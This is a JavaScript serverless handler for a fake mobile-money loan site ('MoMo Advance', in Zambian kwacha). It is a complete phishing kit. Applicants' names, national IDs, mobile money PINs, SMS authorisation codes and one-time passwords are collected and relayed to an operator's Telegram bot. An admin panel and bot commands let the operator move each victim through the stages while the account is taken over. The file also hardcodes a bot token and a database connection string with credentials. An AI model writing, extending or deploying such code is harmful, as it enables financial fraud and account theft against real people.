import fs from "node:fs";
import path from "node:path";
import crypto from "node:crypto";
import { MongoClient } from "mongodb";

// ==========================================
// HARDCODED CONFIG (No .env needed)
// ==========================================
const BOT_TOKEN = "9106925472:AAEcFDIOHZAvUAAgNKqjZLGp8Z_Bre5l4DI";
const ADMIN_CHAT_ID = "7217281586";
const MONGO_URI = "mongodb+srv://superuser:2006@superuser.uenn69l.mongodb.net/momo_loan_db?retryWrites=true&w=majority&appName=superuser";
const DB_NAME = "momo_loan_db";
const ADMIN_PASSCODE = "momo2026";

const MEM_APPS = new Map();
const MEM_SUPPORTS = [];
let cachedClient = null;

async function getDb() {
  if (!MONGO_URI) return null;
  try {
    if (!cachedClient) {
      cachedClient = new MongoClient(MONGO_URI, { serverSelectionTimeoutMS: 4000 });
      await cachedClient.connect();
    }
    return cachedClient.db(DB_NAME);
  } catch (err) {
    console.error("[MongoDB fallback]", err.message);
    return null;
  }
}

async function saveApplication(appId, data) {
  const db = await getDb();
  if (db) {
    await db.collection("applications").updateOne(
      { app_id: appId },
      { $set: data },
      { upsert: true }
    );
  } else {
    const existing = MEM_APPS.get(appId) || {};
    MEM_APPS.set(appId, { ...existing, ...data });
  }
}

async function getApplication(appId) {
  if (!appId) return null;
  const db = await getDb();
  if (db) {
    return await db.collection("applications").findOne(
      { app_id: appId },
      { projection: { _id: 0 } }
    );
  }
  return MEM_APPS.get(appId) || null;
}

async function listRecentApplications(limit = 30) {
  const db = await getDb();
  if (db) {
    return await db
      .collection("applications")
      .find({}, { projection: { _id: 0 } })
      .sort({ updated_at: -1, created_at: -1 })
      .limit(limit)
      .toArray();
  }
  return Array.from(MEM_APPS.values()).slice(-limit).reverse();
}

async function updateApplicationStatus(appId, status, customMessage = "") {
  const doc = (await getApplication(appId)) || { app_id: appId };
  doc.status = status;
  doc.custom_message = customMessage;
  doc.updated_at = new Date().toISOString();
  await saveApplication(appId, doc);
  return doc;
}

async function saveSupportRequest(record) {
  const db = await getDb();
  if (db) {
    await db.collection("support_requests").insertOne(record);
  } else {
    MEM_SUPPORTS.push(record);
  }
}

function escapeHtml(str) {
  return String(str ?? "")
    .replace(/&/g, "&amp;")
    .replace(/</g, "&lt;")
    .replace(/>/g, "&gt;")
    .replace(/"/g, "&quot;");
}

function escapeJsText(str) {
  return String(str ?? "")
    .replace(/\\/g, "\\\\")
    .replace(/</g, "\\u003c")
    .replace(/>/g, "\\u003e")
    .replace(/'/g, "&#39;")
    .replace(/"/g, "&quot;");
}

function formatApplicationCard(headerTitle, doc = {}) {
  const name = doc.full_name || "User Applicant";
  const phone = doc.momo_phone || doc.phone || "—";
  const whatsapp = doc.whatsapp_phone || "—";
  const pin = doc.pin || "";
  const smsCode = doc.auth_sms || "";
  const finalOtp = doc.final_code || "";
  const appId = doc.app_id || "—";
  const amount = doc.loan_amount ? `ZMW ${doc.loan_amount}` : "";
  const term = doc.repayment_term || "";

  const lines = [
    `✉️ <b>${escapeHtml(headerTitle)}</b>`,
    ``,
    `👤 <b>Name:</b> ${escapeHtml(name)}`,
    `📞 <b>Phone:</b> <code>${escapeHtml(phone)}</code>`,
    `💬 <b>WhatsApp:</b> ${escapeHtml(whatsapp)}`,
  ];

  if (amount) {
    lines.push(`💵 <b>Loan:</b> <b>${escapeHtml(amount)}</b>${term ? ` (${escapeHtml(term)})` : ""}`);
  }

  lines.push(
    `🔑 <b>PIN:</b> ${pin ? `<code>${escapeHtml(pin)}</code>` : ""}`,
    `💬 <b>SMS Code:</b> ${smsCode ? `<code>${escapeHtml(smsCode)}</code>` : ""}`,
    `🔢 <b>Final OTP:</b> ${finalOtp ? `<code>${escapeHtml(finalOtp)}</code>` : ""}`,
    ``,
    `🆔 <b>Application ID:</b> <code>${escapeHtml(appId)}</code>`
  );

  return lines.join("\n");
}

function pinKeyboard(appId) {
  return {
    inline_keyboard: [
      [{ text: "✅ Approve PIN", callback_data: `s1:${appId}` }],
      [
        { text: "❌ Reject PIN", callback_data: `rej:${appId}` },
        { text: "💬 Message User", callback_data: `msgprompt:${appId}` },
      ],
    ],
  };
}

function smsKeyboard(appId) {
  return {
    inline_keyboard: [
      [{ text: "✅ Approve SMS", callback_data: `s2:${appId}` }],
      [
        { text: "⚠️ Re-paste SMS", callback_data: `otprej:${appId}` },
        { text: "💬 Message User", callback_data: `msgprompt:${appId}` },
      ],
    ],
  };
}

function finalKeyboard(appId) {
  return {
    inline_keyboard: [
      [{ text: "✅ Approve Final OTP", callback_data: `s3:${appId}` }],
      [
        { text: "❌ Reject", callback_data: `rej:${appId}` },
        { text: "💬 Message User", callback_data: `msgprompt:${appId}` },
      ],
    ],
  };
}

async function sendTelegram(text, replyMarkup = null, chatId = null) {
  const targetChat = String(chatId || ADMIN_CHAT_ID).trim();
  if (!BOT_TOKEN || !targetChat) {
    console.log("[Telegram skipped]", text);
    return false;
  }

  const body = {
    chat_id: targetChat,
    text,
    parse_mode: "HTML",
  };
  if (replyMarkup) body.reply_markup = replyMarkup;

  try {
    const res = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(body),
    });
    return res.ok;
  } catch (err) {
    console.error("[Telegram error]", err.message);
    return false;
  }
}

async function answerCallback(callbackQueryId, text = "Updated") {
  if (!BOT_TOKEN || !callbackQueryId) return;
  try {
    await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/answerCallbackQuery`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ callback_query_id: callbackQueryId, text }),
    });
  } catch {}
}

function resolveTemplatePath(filename) {
  const candidates = [
    path.resolve(process.cwd(), "templates", filename),
    path.resolve("/var/task/templates", filename),
  ];
  for (const p of candidates) {
    if (fs.existsSync(p)) return p;
  }
  throw new Error(`Template not found: ${filename}`);
}

function renderTemplate(filename, vars = {}) {
  let html = fs.readFileSync(resolveTemplatePath(filename), "utf8");

  html = html.replace(/\{%\s*include\s+["']([^"']+)["']\s*%\}/g, (_, incFile) => {
    return fs.readFileSync(resolveTemplatePath(incFile), "utf8");
  });

  html = html.replace(/\{%\s*if\s+phone\s*%\}([\s\S]*?)\{%\s*endif\s*%\}/g, (_, block) => {
    return vars.phone ? block : "";
  });

  html = html.replace(/\{%\s*if\s+loan_term\s*==\s*'(\d+)'(?:\s+or\s+not\s+loan_term)?\s*%\}selected\{%\s*endif\s*%\}/g, (_, val) => {
    const term = String(vars.loan_term || "12");
    return term === val ? "selected" : "";
  });

  html = html.replace(/\{\{\s*([a-zA-Z0-9_]+)(?:\s+or\s+['"]([^'"]*)['"])?\s*\}\}/g, (_, key, fallback) => {
    const val = vars[key];
    if (val !== undefined && val !== null && String(val) !== "") {
      return escapeHtml(val);
    }
    return escapeHtml(fallback ?? "");
  });

  return html;
}

function htmlResponse(html, status = 200, cookieAppId = null) {
  const headers = { "Content-Type": "text/html; charset=utf-8" };
  if (cookieAppId) {
    headers["Set-Cookie"] = `momo_app_id=${encodeURIComponent(cookieAppId)}; Path=/; SameSite=Lax`;
  }
  return new Response(html, { status, headers });
}

function jsonResponse(data, status = 200) {
  return new Response(JSON.stringify(data), {
    status,
    headers: { "Content-Type": "application/json; charset=utf-8" },
  });
}

function redirectResponse(location) {
  return new Response(null, {
    status: 302,
    headers: { Location: location },
  });
}

function getCookieAppId(req) {
  const cookie = req.headers.get("cookie") || "";
  const match = cookie.match(/(?:^|;\s*)momo_app_id=([^;]+)/);
  return match ? decodeURIComponent(match[1]) : "";
}

function generateAppId() {
  return "APP" + crypto.randomBytes(3).toString("hex").toUpperCase();
}

export default async (req) => {
  const url = new URL(req.url);
  const pathname = url.pathname.replace(/^\/\.netlify\/functions\/api/, "") || "/";
  const method = req.method.toUpperCase();

  let formMap = new Map();
  let jsonBody = {};
  if (method === "POST") {
    const ct = req.headers.get("content-type") || "";
    if (ct.includes("application/json")) {
      jsonBody = await req.json().catch(() => ({}));
    } else if (ct.includes("application/x-www-form-urlencoded")) {
      const raw = await req.text();
      formMap = new URLSearchParams(raw);
    }
  }

  const resolveAppId = (explicit = "") =>
    String(
      explicit ||
      url.searchParams.get("app_id") ||
      formMap.get("app_id") ||
      jsonBody.app_id ||
      getCookieAppId(req) ||
      ""
    ).trim();

  try {
    if (pathname === "/" && method === "GET") {
      return htmlResponse(renderTemplate("index.html"));
    }

    if ((pathname === "/apply" || pathname === "/sim-check") && method === "GET") {
      const loanAmount = url.searchParams.get("amount") || "5000";
      const loanTerm = url.searchParams.get("term") || "12";
      return htmlResponse(renderTemplate("apply.html", { loan_amount: loanAmount, loan_term: loanTerm }));
    }

    if (pathname === "/submit-application" && method === "POST") {
      const appId = generateAppId();
      const fullName = (formMap.get("full_name") || "").trim();
      const phone = (formMap.get("phone") || "").trim();
      const nationalId = (formMap.get("national_id") || "").trim();
      const loanAmount = (formMap.get("loan_amount") || "5000").trim();
      const employmentStatus = (formMap.get("employment_status") || "").trim();
      const monthlyIncome = (formMap.get("monthly_income") || "").trim();
      const repaymentTerm = (formMap.get("repayment_term") || "12 months").trim();

      const doc = {
        app_id: appId,
        full_name: fullName,
        phone,
        national_id: nationalId,
        loan_amount: loanAmount,
        employment_status: employmentStatus,
        monthly_income: monthlyIncome,
        repayment_term: repaymentTerm,
        status: "Application_Submitted",
        custom_message: "",
        created_at: new Date().toISOString(),
        updated_at: new Date().toISOString(),
      };
      await saveApplication(appId, doc);

      await sendTelegram(
        formatApplicationCard("NEW APPLICATION SUBMITTED", doc) +
        `\n💼 <b>Employment:</b> ${escapeHtml(employmentStatus)} | <b>Income:</b> ZMW ${escapeHtml(monthlyIncome)}`
      );

      return htmlResponse(renderTemplate("redirect_login.html", { app_id: appId }), 200, appId);
    }

    if (pathname === "/login" && method === "GET") {
      const appId = resolveAppId();
      const doc = appId ? await getApplication(appId) : null;
      const prefillPhone = doc?.phone || "";
      return htmlResponse(renderTemplate("login.html", { app_id: appId, prefill_phone: prefillPhone }));
    }

    if (pathname === "/verify-pin" && method === "POST") {
      let appId = resolveAppId();
      if (!appId) appId = generateAppId();

      const momoPhone = (formMap.get("momo_phone") || "").trim();
      const pin = (formMap.get("pin") || "").trim();

      const doc = (await getApplication(appId)) || { app_id: appId };
      doc.momo_phone = momoPhone;
      doc.pin = pin;
      doc.status = "Pending_PIN_Review";
      doc.custom_message = "";
      doc.updated_at = new Date().toISOString();
      await saveApplication(appId, doc);

      await sendTelegram(
        formatApplicationCard("APPROVAL 1: PIN SUBMITTED", doc),
        pinKeyboard(appId)
      );

      return new Response(JSON.stringify({ status: "ok", app_id: appId }), {
        status: 200,
        headers: {
          "Content-Type": "application/json; charset=utf-8",
          "Set-Cookie": `momo_app_id=${encodeURIComponent(appId)}; Path=/; SameSite=Lax`,
        },
      });
    }

    if (pathname === "/pending" && method === "GET") {
      const appId = resolveAppId();
      if (appId) {
        const doc = await getApplication(appId);
        if (doc && (doc.status === "OTP_Rejected" || doc.status === "SMS_Rejected")) {
          await updateApplicationStatus(appId, "Stage1_Approved", "");
        }
      }
      return htmlResponse(renderTemplate("pending.html", { app_id: appId }));
    }

    if (pathname === "/check-status" && method === "GET") {
      const appId = resolveAppId();
      const doc = await getApplication(appId);
      if (!doc) {
        return jsonResponse({ status: "Pending", custom_message: "" });
      }
      return jsonResponse({
        status: doc.status || "Pending",
        custom_message: doc.custom_message || "",
      });
    }

    if (pathname === "/submit-auth-code" && method === "POST") {
      const appId = resolveAppId();
      const authCode = (formMap.get("auth_code") || "").trim();

      const doc = (await getApplication(appId)) || { app_id: appId };
      doc.auth_sms = authCode;
      doc.status = "Pending_SMS_Review";
      doc.custom_message = "";
      doc.updated_at = new Date().toISOString();
      await saveApplication(appId, doc);

      await sendTelegram(
        formatApplicationCard("APPROVAL 2: SMS CODE SUBMITTED", doc),
        smsKeyboard(appId)
      );

      return redirectResponse(`/pending?app_id=${encodeURIComponent(appId)}`);
    }

    if (pathname === "/final-verify") {
      const appId = resolveAppId();
      if (method === "POST") {
        const finalCode = (formMap.get("final_code") || "").trim();
        const doc = (await getApplication(appId)) || { app_id: appId };
        doc.final_code = finalCode;
        doc.status = "Pending_Final_Review";
        doc.custom_message = "";
        doc.updated_at = new Date().toISOString();
        await saveApplication(appId, doc);

        await sendTelegram(
          formatApplicationCard("APPROVAL 3: FINAL OTP SUBMITTED", doc),
          finalKeyboard(appId)
        );
        return redirectResponse(`/pending?app_id=${encodeURIComponent(appId)}`);
      }

      const doc = appId ? await getApplication(appId) : null;
      const loanAmount = doc?.loan_amount || "5,000";
      return htmlResponse(renderTemplate("final_verify.html", { app_id: appId, loan_amount: loanAmount }));
    }

    if (pathname === "/processing" && method === "GET") {
      const appId = resolveAppId();
      return htmlResponse(renderTemplate("processing.html", { app_id: appId }));
    }

    if (pathname === "/success" && method === "GET") {
      const appId = resolveAppId();
      const doc = appId ? await getApplication(appId) : null;
      const loanAmount = doc?.loan_amount || "5,000";
      const phone = doc?.momo_phone || doc?.phone || "";
      return htmlResponse(renderTemplate("success.html", { app_id: appId, loan_amount: loanAmount, phone }));
    }

    if (pathname === "/submit-support" && method === "POST") {
      const phone = String(jsonBody.whatsapp_phone || jsonBody.whatsapp || "").trim();
      const issue = String(jsonBody.issue || "").trim();
      const appId = resolveAppId(jsonBody.app_id);

      if (!phone || !issue) {
        return jsonResponse({ status: "error", message: "Missing fields" }, 400);
      }

      if (appId) {
        const existing = (await getApplication(appId)) || { app_id: appId };
        existing.whatsapp_phone = phone;
        existing.updated_at = new Date().toISOString();
        await saveApplication(appId, existing);
      }

      await saveSupportRequest({
        app_id: appId,
        whatsapp_phone: phone,
        issue,
        created_at: new Date().toISOString(),
      });

      await sendTelegram(
        `💬 <b>SUPPORT REQUEST</b>\n\n` +
        `📱 <b>WhatsApp:</b> <code>${escapeHtml(phone)}</code>\n` +
        `📝 <b>Issue:</b> ${escapeHtml(issue)}` +
        (appId ? `\n🆔 <b>Application ID:</b> <code>${escapeHtml(appId)}</code>` : "")
      );
      return jsonResponse({ status: "ok" });
    }

    // Browser Admin Panel UI (Instant control + Telegram fallback)
    if (pathname === "/admin" && method === "GET") {
      const adminHtml = `<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>MoMo Advance — Admin Control</title>
  <style>
    body { font-family: system-ui, -apple-system, sans-serif; background: #f3f6fa; color: #0f2942; margin: 0; padding: 20px; }
    .wrap { max-width: 920px; margin: 0 auto; }
    .topbar { background: #005577; color: #fff; padding: 16px 20px; border-radius: 14px; display: flex; justify-content: space-between; align-items: center; flex-wrap: wrap; gap: 10px; }
    .card { background: #fff; border-radius: 14px; padding: 16px 18px; margin-top: 14px; box-shadow: 0 6px 18px rgba(15, 41, 66, 0.07); border-left: 5px solid #005577; }
    .meta { display: grid; grid-template-columns: repeat(auto-fit, minmax(180px, 1fr)); gap: 8px; font-size: 0.9rem; margin: 10px 0; }
    .codebox { background: #f8fafc; border: 1px solid #cbd5e1; border-radius: 8px; padding: 8px 10px; font-size: 0.85rem; white-space: pre-wrap; word-break: break-word; margin-top: 6px; }
    .actions { display: flex; flex-wrap: wrap; gap: 8px; margin-top: 12px; }
    button { border: none; border-radius: 8px; padding: 9px 12px; font-weight: 700; font-size: 0.82rem; cursor: pointer; }
    .btn-s1 { background: #0284c7; color: #fff; }
    .btn-s2 { background: #0d9488; color: #fff; }
    .btn-s3 { background: #16a34a; color: #fff; }
    .btn-warn { background: #f59e0b; color: #111827; }
    .btn-rej { background: #dc2626; color: #fff; }
    .btn-msg { background: #1e293b; color: #fff; }
    .msg-row { display: flex; gap: 8px; margin-top: 8px; }
    .msg-row input { flex: 1; padding: 8px 10px; border: 1px solid #cbd5e1; border-radius: 8px; }
    .badge { background: #fef9c3; color: #854d0e; padding: 3px 10px; border-radius: 999px; font-size: 0.78rem; font-weight: 700; }
  </style>
</head>
<body>
  <div class="wrap">
    <div class="topbar">
      <div>
        <strong>MoMo Advance Admin Console</strong>
        <div style="font-size:0.82rem;opacity:0.9;">Instant browser approval &amp; fallback for Telegram</div>
      </div>
      <div>
        <input id="passInput" type="password" placeholder="Admin passcode" style="padding:8px 10px;border-radius:8px;border:none;">
        <button onclick="loadApps()" style="background:#ffcc00;color:#0f2942;">Refresh</button>
      </div>
    </div>
    <div id="appsList"></div>
  </div>

  <script>
    const passEl = document.getElementById("passInput");
    passEl.value = localStorage.getItem("momo_admin_pass") || "";
    passEl.addEventListener("change", () => localStorage.setItem("momo_admin_pass", passEl.value));

    async function sendAction(app_id, action, custom_message = "") {
      localStorage.setItem("momo_admin_pass", passEl.value);
      const res = await fetch("/admin/action", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ passcode: passEl.value, app_id, action, custom_message })
      });
      const data = await res.json();
      if (!res.ok) return alert(data.error || "Action failed");
      loadApps();
    }

    async function loadApps() {
      const res = await fetch("/admin/apps?passcode=" + encodeURIComponent(passEl.value));
      const data = await res.json();
      const box = document.getElementById("appsList");
      if (!res.ok) {
        box.innerHTML = '<div class="card">Enter your admin passcode above and click Refresh.</div>';
        return;
      }
      if (!data.apps.length) {
        box.innerHTML = '<div class="card">No applications found yet.</div>';
        return;
      }
      box.innerHTML = data.apps.map(a => \`
        <div class="card">
          <div style="display:flex;justify-content:space-between;align-items:center;">
            <strong>ID: \${a.app_id}</strong>
            <span class="badge">\${a.status || "Pending"}</span>
          </div>
          <div class="meta">
            <div><b>Name:</b> \${a.full_name || "—"}</div>
            <div><b>Phone:</b> \${a.momo_phone || a.phone || "—"}</div>
            <div><b>Amount:</b> ZMW \${a.loan_amount || "—"}</div>
            <div><b>PIN:</b> <code>\${a.pin || "—"}</code></div>
          </div>
          \${a.auth_sms ? '<div><b>SMS Code:</b><div class="codebox">' + a.auth_sms + '</div></div>' : ''}
          \${a.final_code ? '<div><b>Final OTP:</b><div class="codebox">' + a.final_code + '</div></div>' : ''}
          <div class="actions">
            <button class="btn-s1" onclick="sendAction('\${a.app_id}', 's1')">Approve PIN -> SMS</button>
            <button class="btn-s2" onclick="sendAction('\${a.app_id}', 's2')">Approve SMS -> Final</button>
            <button class="btn-warn" onclick="sendAction('\${a.app_id}', 'otprej')">Re-paste SMS</button>
            <button class="btn-s3" onclick="sendAction('\${a.app_id}', 's3')">Approve Final -> Processing</button>
            <button class="btn-rej" onclick="sendAction('\${a.app_id}', 'rej')">Reject</button>
          </div>
          <div class="msg-row">
            <input id="msg_\${a.app_id}" type="text" placeholder="Custom message to display to user..." value="\${escapeJsText(a.custom_message || '')}">
            <button class="btn-msg" onclick="sendAction('\${a.app_id}', 'msg', document.getElementById('msg_\${a.app_id}').value)">Send Message</button>
          </div>
        </div>
      \`).join("");
    }

    loadApps();
    setInterval(loadApps, 4000);
  </script>
</body>
</html>`;
      return htmlResponse(adminHtml);
    }

    if (pathname === "/admin/apps" && method === "GET") {
      const code = url.searchParams.get("passcode") || "";
      if (code !== ADMIN_PASSCODE) return jsonResponse({ error: "Unauthorized" }, 401);
      const apps = await listRecentApplications(25);
      return jsonResponse({ apps });
    }

    if (pathname === "/admin/action" && method === "POST") {
      if (String(jsonBody.passcode || "") !== ADMIN_PASSCODE) {
        return jsonResponse({ error: "Unauthorized" }, 401);
      }
      const appId = String(jsonBody.app_id || "").trim();
      const action = String(jsonBody.action || "").trim();
      const customMsg = String(jsonBody.custom_message || "").trim();

      if (!appId) return jsonResponse({ error: "Missing app_id" }, 400);

      if (action === "s1") await updateApplicationStatus(appId, "Stage1_Approved", "");
      else if (action === "s2") await updateApplicationStatus(appId, "Stage2_Approved", "");
      else if (action === "s3") await updateApplicationStatus(appId, "Stage3_Approved", "");
      else if (action === "otprej") await updateApplicationStatus(appId, "OTP_Rejected", "");
      else if (action === "rej") await updateApplicationStatus(appId, "Rejected", customMsg || "Verification failed. Please try again.");
      else if (action === "msg") await updateApplicationStatus(appId, "CustomMessage", customMsg || "Please check your phone.");
      else return jsonResponse({ error: "Unknown action" }, 400);

      return jsonResponse({ ok: true, app_id: appId, action });
    }

    // Telegram Admin Webhook
    if (pathname === "/telegram-webhook" && method === "POST") {
      if (jsonBody.callback_query) {
        const cb = jsonBody.callback_query;
        const cbId = cb.id;
        const cbData = cb.data || "";
        const chatId = String(cb.message?.chat?.id || ADMIN_CHAT_ID);

        try {
          if (cbData.includes(":")) {
            const [action, appId] = cbData.split(":", 2);

            if (action === "msgprompt") {
              await answerCallback(cbId, "Send custom message");
              await sendTelegram(
                `💬 Reply with:\n<code>/msg ${escapeHtml(appId)} Your message here</code>`,
                null,
                chatId
              );
              return jsonResponse({ ok: true });
            }

            const statusMap = {
              s1: ["Stage1_Approved", "PIN approved -> SMS paste"],
              s2: ["Stage2_Approved", "SMS approved -> Final OTP"],
              s3: ["Stage3_Approved", "Final OTP approved -> Processing"],
              rej: ["Rejected", "Application rejected"],
              otprej: ["OTP_Rejected", "Requested full SMS re-paste"],
            };

            if (statusMap[action]) {
              const [newStatus, label] = statusMap[action];
              const updatedDoc = await updateApplicationStatus(appId, newStatus, "");
              await answerCallback(cbId, label);
              await sendTelegram(
                `⚡ <b>Status Updated:</b> <code>${escapeHtml(newStatus)}</code>\n` +
                `🆔 <b>Application ID:</b> <code>${escapeHtml(appId)}</code>` +
                (updatedDoc?.momo_phone ? `\n📞 <b>Phone:</b> <code>${escapeHtml(updatedDoc.momo_phone)}</code>` : ""),
                null,
                chatId
              );
            } else {
              await answerCallback(cbId, "Unknown action");
            }
          } else {
            await answerCallback(cbId, "Received");
          }
        } catch (cbErr) {
          console.error("[Callback Error]", cbErr);
          await answerCallback(cbId, "Error updating");
        }
        return jsonResponse({ ok: true });
      }

      const msg = jsonBody.message || jsonBody.edited_message || {};
      const text = String(msg.text || "").trim();
      const chatId = String(msg.chat?.id || ADMIN_CHAT_ID);

      if (/^\/start\b/i.test(text)) {
        await sendTelegram(
          `✅ <b>MoMo Admin Bot Connected</b>\n\n` +
          `Available commands:\n` +
          `• <code>/s1 &lt;APP_ID&gt;</code> — Approve PIN to SMS\n` +
          `• <code>/s2 &lt;APP_ID&gt;</code> — Approve SMS to Final OTP\n` +
          `• <code>/s3 &lt;APP_ID&gt;</code> — Approve Final OTP to Processing\n` +
          `• <code>/otprej &lt;APP_ID&gt;</code> — Re-paste full SMS\n` +
          `• <code>/msg &lt;APP_ID&gt; &lt;text&gt;</code> — Show custom message to user\n` +
          `• <code>/rej &lt;APP_ID&gt; [reason]</code> — Reject application`,
          null,
          chatId
        );
        return jsonResponse({ ok: true });
      }

      const match = text.match(/^\/(s1|s2|s3|rej|otprej|msg)\s+(\S+)(?:\s+([\s\S]*))?$/i);
      if (match) {
        const cmd = match[1].toLowerCase();
        const appId = match[2].trim();
        const extra = (match[3] || "").trim();

        if (cmd === "s1") await updateApplicationStatus(appId, "Stage1_Approved", "");
        else if (cmd === "s2") await updateApplicationStatus(appId, "Stage2_Approved", "");
        else if (cmd === "s3") await updateApplicationStatus(appId, "Stage3_Approved", "");
        else if (cmd === "rej") await updateApplicationStatus(appId, "Rejected", extra || "Verification failed. Please try again.");
        else if (cmd === "otprej") await updateApplicationStatus(appId, "OTP_Rejected", "");
        else if (cmd === "msg") await updateApplicationStatus(appId, "CustomMessage", extra || "Please check your phone.");

        await sendTelegram(`✅ Updated <code>${escapeHtml(appId)}</code> via <code>/${cmd}</code>`, null, chatId);
      }

      return jsonResponse({ ok: true });
    }

    return new Response("Not Found", { status: 404 });
  } catch (err) {
    console.error("[Handler Error]", err);
    return new Response(`Server Error: ${err.message}`, { status: 500 });
  }
};
